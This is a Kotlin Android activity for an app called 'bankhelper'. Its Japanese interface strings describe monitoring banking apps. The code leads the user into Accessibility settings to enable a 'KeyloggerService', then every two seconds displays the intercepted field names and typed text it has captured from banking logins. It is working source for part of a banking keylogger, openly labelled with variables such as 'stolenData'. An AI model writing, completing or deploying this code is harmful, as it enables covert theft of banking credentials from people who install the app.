package com.example.bankhelper

import android.content.Intent
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.Button
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var stolenDataText: TextView
    private val handler = Handler(Looper.getMainLooper())

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        stolenDataText = findViewById(R.id.stolenDataText)
        val enableButton = findViewById<Button>(R.id.enableButton)
        val refreshButton = findViewById<Button>(R.id.refreshButton)

        enableButton.setOnClickListener {
            // アクセシビリティ設定画面へ誘導
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            startActivity(intent)
        }

        refreshButton.setOnClickListener {
            updateStolenDataDisplay()
        }

        // 定期的に更新
        startPeriodicUpdate()
    }

    override fun onResume() {
        super.onResume()
        updateStatus()
        updateStolenDataDisplay()
    }

    private fun updateStatus() {
        val enabled = isAccessibilityServiceEnabled()
        statusText.text = if (enabled) {
            "✅ サービス有効 - 銀行アプリを監視中..."
        } else {
            "❌ サービス無効 - 下のボタンで有効化してください"
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val service = "$packageName/${KeyloggerService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        return enabledServices.contains(service)
    }

    private fun updateStolenDataDisplay() {
        val data = KeyloggerService.stolenData
        if (data.isEmpty()) {
            stolenDataText.text = "傍受データなし\n\n銀行アプリでログインしてみてください"
        } else {
            val sb = StringBuilder()
            sb.appendLine("=== 傍受データ (${data.size}件) ===\n")
            data.takeLast(15).forEach { entry ->
                val fieldName = entry.fieldId?.substringAfterLast("/") ?: "unknown"
                sb.appendLine("[$fieldName]")
                sb.appendLine("  ${entry.text}")
                sb.appendLine()
            }
            stolenDataText.text = sb.toString()
        }
    }

    private fun startPeriodicUpdate() {
        handler.postDelayed(object : Runnable {
            override fun run() {
                updateStatus()
                updateStolenDataDisplay()
                handler.postDelayed(this, 2000)
            }
        }, 2000)
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacksAndMessages(null)
    }
}
